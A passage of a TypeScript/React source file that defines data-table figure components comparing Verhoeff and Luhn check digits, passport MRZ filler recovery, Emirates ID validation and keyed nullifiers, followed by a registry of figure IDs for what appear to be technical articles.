    <Frame kicker="12-digit numbers, every error of each kind on 3,000 of them" title="Verhoeff catches what Luhn can't">
      <div style={{ display: "grid", gridTemplateColumns: "2.2fr 1fr 1fr", fontFamily: sans }}>
        <div style={head}>Error</div>
        <div style={{ ...head, color: color.accent }}>Verhoeff caught</div>
        <div style={{ ...head, color: color.warm }}>Luhn caught</div>
        {rows.map(([k, v, l], i) => (
          <div key={k} style={{ display: "contents" }}>
            <div style={{ ...cell, color: color.ink }}>{k}</div>
            <div style={{ ...cell, color: color.ink, fontFamily: mono, background: color.accentDim, paddingLeft: 14 }}>{v}</div>
            <div style={{ ...cell, color: i === 3 ? color.warm : color.ink, fontFamily: mono }}>{l}</div>
          </div>
        ))}
      </div>
    </Frame>
  );
}

/* MRZ fillers dropped by OCR --------------------------------------------------------------------------- */
export function FigMrzFiller() {
  const rows: [string, string, string, string?][] = [
    ["Line 2, fillers at field ends", "Rebuild by field + check digits", "100% right"],
    ["Line 2, fillers at field ends", "Pad the end to 44 characters", "6.7% right", "warm"],
    ["Line 2, filler inside a field", "Rebuild by field + check digits", "21.1% wrong", "warm"],
    ["Name line, read correctly", "Rule: K touching < becomes <", "38.5% left intact", "warm"],
    ["Name line, read correctly", "Fix only the end padding", "100% left intact"],
  ];
  const head = { fontFamily: mono, fontSize: 19, letterSpacing: 1, textTransform: "uppercase", color: color.muted, paddingBottom: 14 } as const;
  const cell = { fontSize: 28, padding: "20px 14px 20px 0", borderTop: `1px solid ${color.line}` } as const;
  return (
    <Frame kicker="Passport MRZ, OCR dropped or misread the < fillers" title="Check digits rebuild line 2; names need a narrow rule">
      <div style={{ display: "grid", gridTemplateColumns: "1.3fr 1.5fr 0.9fr", fontFamily: sans }}>
        <div style={head}>Case</div>
        <div style={head}>Approach</div>
        <div style={{ ...head, color: color.accent }}>Result</div>
        {rows.map(([c, a, r, tone]) => (
          <div key={c + a} style={{ display: "contents" }}>
            <div style={{ ...cell, color: color.muted }}>{c}</div>
            <div style={{ ...cell, color: color.ink }}>{a}</div>
            <div style={{ ...cell, fontFamily: mono, color: tone ? color.warm : color.accent }}>{r}</div>
          </div>
        ))}
      </div>
    </Frame>
  );
}

/* Emirates ID validation -------------------------------------------------------------------------------- */
export function FigEmiratesId() {
  const rows: [string, string, string, string][] = [
    ["Single-digit typos (216,000)", "Format check", "100% accepted", "warm"],
    ["Single-digit typos (216,000)", "Format + Luhn", "0% accepted", "accent"],
    ["Neighbour swaps (19,419)", "Format check", "100% accepted", "warm"],
    ["Neighbour swaps (19,419)", "Format + Luhn", "2.1% accepted", "warm"],
    ["Same swaps, read from the MRZ", "Luhn + composite check digit", "0 accepted", "accent"],
  ];
  const head = { fontFamily: mono, fontSize: 19, letterSpacing: 1, textTransform: "uppercase", color: color.muted, paddingBottom: 14 } as const;
  const cell = { fontSize: 28, padding: "20px 14px 20px 0", borderTop: `1px solid ${color.line}` } as const;
  return (
    <Frame kicker="Emirates ID numbers: 784, 11 digits, a Luhn check digit" title="A pattern match accepts every typo">
      <div style={{ display: "grid", gridTemplateColumns: "1.4fr 1.3fr 0.9fr", fontFamily: sans }}>
        <div style={head}>Mistake</div>
        <div style={head}>Check</div>
        <div style={{ ...head, color: color.accent }}>Result</div>
        {rows.map(([m, c, r, tone]) => (
          <div key={m + c} style={{ display: "contents" }}>
            <div style={{ ...cell, color: color.muted }}>{m}</div>
            <div style={{ ...cell, color: color.ink }}>{c}</div>
            <div style={{ ...cell, fontFamily: mono, color: tone === "warm" ? color.warm : color.accent }}>{r}</div>
          </div>
        ))}
      </div>
    </Frame>
  );
}

/* Device-keyed nullifier ------------------------------------------------------------------------------- */
export function FigNullifier() {
  const rows: [string, string, string][] = [
    ["Four spellings of one ID, no normalising", "4 distinct nullifiers", "warm"],
    ["Four spellings, after normalising", "1 nullifier", "accent"],
    ["Same ID, same device key", "same nullifier (reuse caught)", "accent"],
    ["Same ID, a different device key", "different nullifier", "accent"],
    ["Same digits, a different document type", "different nullifier", "accent"],
    ["Nullifier equals a plain SHA-256 of the ID", "no (it is keyed)", "accent"],
  ];
  const head = { fontFamily: mono, fontSize: 19, letterSpacing: 1, textTransform: "uppercase", color: color.muted, paddingBottom: 14 } as const;
  const cell = { fontSize: 27, padding: "18px 14px 18px 0", borderTop: `1px solid ${color.line}` } as const;
  return (
    <Frame kicker="HMAC(device_secret, docType + normalised ID), tested" title="One ID, one nullifier, and only on this device">
      <div style={{ display: "grid", gridTemplateColumns: "1.5fr 1fr", fontFamily: sans }}>
        <div style={head}>Input</div>
        <div style={{ ...head, color: color.accent }}>Stored nullifier</div>
        {rows.map(([m, r, tone]) => (
          <div key={m} style={{ display: "contents" }}>
            <div style={{ ...cell, color: color.ink }}>{m}</div>
            <div style={{ ...cell, fontFamily: mono, color: tone === "warm" ? color.warm : color.accent }}>{r}</div>
          </div>
        ))}
      </div>
    </Frame>
  );
}

export const figures = [
  { id: "fig-passport-ocr-vs-nfc", component: FigOcrVsNfc },
  { id: "fig-kyc-data-retention", component: FigKycRetention },
  { id: "fig-liveness-apcer", component: FigLivenessApcer },
  { id: "fig-ann-recall", component: FigAnnRecall },
  { id: "fig-latency-percentiles", component: FigLatencyPercentiles },
  { id: "fig-exif-orientation", component: FigExifOrientation },
  { id: "fig-asyncio-timeout", component: FigAsyncioTimeout },
  { id: "fig-idempotency-keys", component: FigIdempotencyKeys },
  { id: "fig-calibration", component: FigCalibration },
  { id: "fig-cancel-on-disconnect", component: FigCancelOnDisconnect },
  { id: "fig-fts5-stemming", component: FigFts5Stemming },
  { id: "fig-upload-magic-bytes", component: FigMagicBytes },
  { id: "fig-dst-schedule", component: FigDstSchedule },
  { id: "fig-pii-redaction", component: FigPiiRedaction },
  { id: "fig-judge-kappa", component: FigJudgeKappa },
  { id: "fig-active-liveness", component: FigActiveLiveness },
  { id: "fig-aml-structuring", component: FigAmlStructuring },
  { id: "fig-kyb-ownership", component: FigKybOwnership },
  { id: "fig-kyc-selfie-match", component: FigKycSelfieMatch },
  { id: "fig-cdd-edd-risk", component: FigCddEdd },
  { id: "fig-voice-tool-calls", component: FigVoiceToolCalls },
  { id: "fig-ocr-metrics", component: FigOcrMetrics },
  { id: "fig-mrz-fields", component: FigMrzFields },
  { id: "fig-webhook-signatures", component: FigWebhookSignatures },
  { id: "fig-partial-json", component: FigPartialJson },
  { id: "fig-passport-bac-keys", component: FigPassportBacKeys },
  { id: "fig-similarity-metrics", component: FigSimilarityMetrics },
  { id: "fig-passive-auth", component: FigPassiveAuth },
  { id: "fig-vapi-hmac", component: FigVapiHmac },
  { id: "fig-approval-flow", component: FigApprovalFlow },
  { id: "fig-guest-otp", component: FigGuestOtp },
  { id: "fig-ssrf-guard", component: FigSsrfGuard },
  { id: "fig-csv-injection", component: FigCsvInjection },
  { id: "fig-outreach-guardrails", component: FigOutreachGuardrails },
  { id: "fig-http-ranges", component: FigHttpRanges },
  { id: "fig-approval-states", component: FigApprovalStates },
  { id: "fig-otp-flow", component: FigOtpFlow },
  { id: "fig-ssrf-pipeline", component: FigSsrfPipeline },
  { id: "fig-csv-sheet", component: FigCsvSheet },
  { id: "fig-guardrail-pipeline", component: FigGuardrailPipeline },
  { id: "fig-range-resume", component: FigRangeResume },
  { id: "fig-liveness-threats", component: FigLivenessThreats },
  { id: "fig-vector-search-pipeline", component: FigVectorSearchPipeline },
  { id: "fig-averaged-p95", component: FigAveragedP95 },
  { id: "fig-librepods-tray", component: FigLibrePodsTray },
  { id: "fig-mail-cost", component: FigMailCost },
  { id: "fig-gpu-layout", component: FigGpuLayout },
  { id: "fig-process-nodes", component: FigProcessNodes },
  { id: "fig-compliance-map", component: FigComplianceMap },
  { id: "fig-chunking", component: FigChunking },
  { id: "fig-compression-loop", component: FigCompressionLoop },
  { id: "fig-kyc-stages", component: FigKycStages },
  { id: "fig-hash-chain", component: FigHashChain },
  { id: "fig-id-preprocess", component: FigIdPreprocess },
  { id: "fig-face-threshold", component: FigFaceThreshold },
  { id: "fig-rrf", component: FigRrf },
  { id: "fig-tool-errors", component: FigToolErrors },
  { id: "fig-canary", component: FigCanary },
  { id: "fig-free-tiers", component: FigFreeTiers },
  { id: "fig-retries", component: FigRetries },
  { id: "fig-detector-bug", component: FigDetectorBug },
  { id: "fig-yaml-colon", component: FigYamlColon },
  { id: "fig-redis-requeue", component: FigRedisRequeue },
  { id: "fig-mx-check", component: FigMxCheck },
  { id: "fig-duplicate-companies", component: FigDuplicateCompanies },
  { id: "fig-field-locks", component: FigFieldLocks },
  { id: "fig-share-generation", component: FigShareGeneration },
  { id: "fig-dhash", component: FigDhash },
  { id: "fig-agent-evals", component: FigAgentEvals },
  { id: "fig-litellm-fix", component: FigLitellmFix },
  { id: "fig-homoglyph", component: FigHomoglyph },
  { id: "fig-idempotent-webhook", component: FigIdempotentWebhook },
  { id: "fig-jwt-checks", component: FigJwtChecks },
  { id: "fig-kanban-orphans", component: FigKanbanOrphans },
  { id: "fig-jwks-local", component: FigJwksLocal },
  { id: "fig-test-assumptions", component: FigTestAssumptions },
  { id: "fig-fk-index", component: FigFkIndex },
  { id: "fig-reader-fixes", component: FigReaderFixes },
  { id: "fig-uk-modulus", component: FigUkModulus },
  { id: "fig-uk-modulus-flow", component: FigUkModulusFlow },
  { id: "fig-verhoeff", component: FigVerhoeff },
  { id: "fig-mrz-filler", component: FigMrzFiller },
  { id: "fig-emirates-id", component: FigEmiratesId },
  { id: "fig-nullifier", component: FigNullifier },
  { id: "fig-xff-hops", component: FigXffHops },
  { id: "fig-migration-history", component: FigMigrationHistory },
  { id: "fig-rls-delete", component: FigRlsDelete },
  { id: "fig-retire-status", component: FigRetireStatus },
  { id: "fig-gather-deadline", component: FigGatherDeadline },
  { id: "fig-routing-checksum", component: FigRoutingChecksum },
  { id: "fig-age-shortcuts", component: FigAgeShortcuts },
  { id: "fig-asyncio-deadlines", component: FigAsyncioTimeoutTimeline },
  { id: "fig-asyncio-deadlines-flow", component: FigAsyncioTimeoutMechanism },
] as const;
